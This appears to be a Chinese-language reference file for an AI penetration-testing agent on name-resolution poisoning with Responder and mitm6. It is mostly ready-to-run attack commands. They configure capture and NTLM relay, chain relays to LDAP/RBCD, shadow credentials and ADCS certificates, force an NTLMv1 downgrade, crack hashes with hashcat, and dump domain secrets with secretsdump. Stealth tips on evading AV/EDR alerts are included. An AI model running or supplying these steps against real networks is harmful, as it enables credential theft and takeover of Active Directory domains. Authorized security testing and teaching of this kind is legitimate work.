---
name: name-resolution-poisoning
description: >-
  Deep-dive into LLMNR/NBT-NS/mDNS poisoning with Responder and mitm6. Covers credential capture workflows, relay target selection, hash format analysis, and attack chaining.
---

# 名称解析投毒 — Responder 与 mitm6 深入解析

> [network-protocol-attacks](./SKILL.md) §2–§4 的补充参考。当你需要详细的 Responder 配置、中继串链或凭据格式分析时加载。
## 1. RESPONDER 配置

### 核心配置 — `/opt/Responder/Responder.conf`

```ini
[Responder Core]
; 开启/关闭特定服务端
SQL      = On
SMB      = On
RDP      = On
Kerberos = On
FTP      = On
POP      = On
SMTP     = On
IMAP     = On
HTTP     = On
HTTPS    = On
DNS      = On
LDAP     = On
DCERPC   = On
WinRM    = On

; 认证类型
; 用于中继时：把 SMB 和 HTTP 设为 Off，避免被本工具截获（交给 ntlmrelayx 处理）
; 用于捕获时：保持 On

[HTTP Server]
; HTTP NTLM 使用的质询值
Challenge = Random
```

### 捕获模式下的 Responder

```bash
# 全量捕获 — 所有协议
responder -I eth0 -dwPv

# 输出目录：/opt/Responder/logs/
# 文件：HTTP-NTLMv2-CLIENT_IP.txt、SMB-NTLMv2-CLIENT_IP.txt 等
# 格式：USER::DOMAIN:challenge:response:blob
```

### 中继模式下的 Responder

```bash
# 在 Responder.conf 中关闭 SMB 与 HTTP 服务端（让 ntlmrelayx 处理认证）
# Responder.conf：SMB = Off、HTTP = Off

responder -I eth0 -dwPv

# 在另一个终端并行执行：
ntlmrelayx.py -tf targets.txt -smb2support
```## 2. 中继目标选择

### 找出未启用 SMB 签名的目标

```bash
# CrackMapExec — 找出未启用 SMB 签名的主机
crackmapexec smb SUBNET/24 --gen-relay-list targets.txt
# 输出：targets.txt，内含不要求签名的主机 IP

# Nmap
job_start(command="nmap -p 445 --script smb2-security-mode SUBNET/24", name="smb-signing-check")   # RAPIER: 后台扫描
# 关注："Message signing enabled but not required"
```

### 按协议划分的中继目标

| 中继目标 | 前提条件 | 命令 | 影响 |
|---|---|---|---|
| SMB | 未要求签名 | `ntlmrelayx.py -tf targets.txt` | 若为管理员则代码执行 |
| LDAP(S) | 域控上未强制签名 | `ntlmrelayx.py -t ldaps://DC` | 修改 AD 对象、RBCD |
| MSSQL | 未启用 EPA | `ntlmrelayx.py -t mssql://DB -q "QUERY"` | 执行 SQL |
| HTTP(S) | 接受 NTLM 认证 | `ntlmrelayx.py -t http://TARGET/endpoint` | 以受害者身份执行 Web 操作 |
| IMAP | 接受 NTLM 认证 | `ntlmrelayx.py -t imap://EXCHANGE` | 访问邮箱 |
| SMTP | 接受 NTLM 认证 | `ntlmrelayx.py -t smtp://EXCHANGE` | 以受害者身份发邮件 |

### 高价值中继链

```bash
# 链 1：Responder → ntlmrelayx → LDAP → RBCD → 银票
ntlmrelayx.py -t ldaps://DC01 --delegate-access
# 创建机器账户、设置 RBCD → 再用 getST.py 申请服务票据

# 链 2：Responder → ntlmrelayx → LDAP → shadow credentials
ntlmrelayx.py -t ldaps://DC01 --shadow-credentials --shadow-target TARGET$

# 链 3：Responder → ntlmrelayx → ADCS → 证书
ntlmrelayx.py -t http://CA01/certsrv/certfnsh.asp --adcs --template DomainController

# 链 4：mitm6 → ntlmrelayx → LDAP → 委派
mitm6 -d domain.com &
ntlmrelayx.py -6 -t ldaps://DC01 -wh fakewpad.domain.com --delegate-access
```## 3. 凭据格式分析

### NetNTLMv1 哈希

```
user::DOMAIN:LM_RESPONSE:NTLM_RESPONSE:SERVER_CHALLENGE
```

- Hashcat 模式：`5500`
- 若 Responder 使用固定质询（`1122334455667788`），可被降级
- 配合固定质询 → 可用 `crack.sh` / 彩虹表瞬间破解

```bash
# 强制降级到 NTLMv1（Responder.conf）：
Challenge = 1122334455667788

# 然后提交到 crack.sh 或使用彩虹表
# 带 ESS 的 NTLMv1：通过 DES 破解提取真实的 NT 哈希
```

### NetNTLMv2 哈希

```
user::DOMAIN:SERVER_CHALLENGE:NTProofStr:BLOB
```

- Hashcat 模式：`5600`
- 无法使用彩虹表（包含随机的客户端质询）
- 需要字典 + 规则攻击

```bash
hashcat -m 5600 ntlmv2_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5600 ntlmv2_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule
```

### 破解优先级

```
1. NTLMv1（模式 5500）→ 优先破解，最快
2. 固定质询的 NTLMv1-ESS → 免费用 crack.sh
3. NTLMv2（模式 5600）→ 字典 + 规则
4. 若破解失败 → 改为中继而非硬破
```## 4. mitm6 详细工作流

### 前置条件

```bash
pip install mitm6
# 依赖：scapy、twisted、ldap3
```

### 攻击流程

```
第 1 步：mitm6 发送 DHCPv6 应答 → 受害者拿到 IPv6，并把攻击者当作 DNS
第 2 步：受害者的 DNS 查询（IPv6）被发往攻击者
第 3 步：攻击者返回 WPAD 配置 → 迫使客户端做 NTLM 认证
第 4 步：ntlmrelayx 截获 NTLM 并中继到目标
```

```bash
# 终端 1：mitm6
mitm6 -d domain.com -i eth0

# 终端 2：ntlmrelayx 中继到 LDAP
ntlmrelayx.py -6 -t ldaps://DC01.domain.com -wh fakewpad.domain.com -l lootdir

# -6       : 监听 IPv6
# -wh      : 要注入的 WPAD 主机
# -l       : 导出数据的存放目录
# --delegate-access : 创建机器账户并设置 RBCD
```

### 中继成功后的后利用

```bash
# 若 --delegate-access 成功：
# 1. 通过 RBCD 申请服务票据
getST.py -spn cifs/TARGET.domain.com -impersonate administrator \
    domain.com/'MACHINE$':'PASSWORD' -dc-ip DC_IP

# 2. 使用票据
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass TARGET.domain.com
```## 5. 故障排查

| 问题 | 原因 | 解决办法 |
|---|---|---|
| 抓不到哈希 | 组策略关闭了 LLMNR/NBT-NS | 改用 mitm6（DHCPv6 更难被关闭） |
| 只抓到机器账户 | 机器发起的查询比用户多 | 等待，并主动触发用户查询（例如钓鱼链接指向 `\\attacker\share`） |
| 中继报 "signing required" | 目标强制 SMB 签名 | 改为中继到 LDAP/HTTP/MSSQL |
| mitm6 没有响应 | 目标上禁用了 IPv6 | 退回 LLMNR/WPAD |
| NTLMv2 破解不出来 | 口令强度高 | 改用中继，不要浪费时间硬破 |
| Responder 冲突 | 网络上已有另一个 LLMNR 响应器 | 检查是否存在合法的 WPAD/LLMNR，先用 `-A` 模式观察 |
## 6. OPSEC 注意事项

- 先以分析模式（`-A`）运行 Responder，评估流量情况
- 把投毒范围限制在特定目标上，减少噪声
- 仅在需要降级到 NTLMv1 时才在 Responder 中加 `--lm` 标志
- mitm6 会影响整个网段的主机 — 用 `-hw` 过滤目标
- 攻击结束后清理 DHCPv6 租约（它们会残留约 300 秒）
- 留意 AV/EDR 是否针对工具特征发出告警
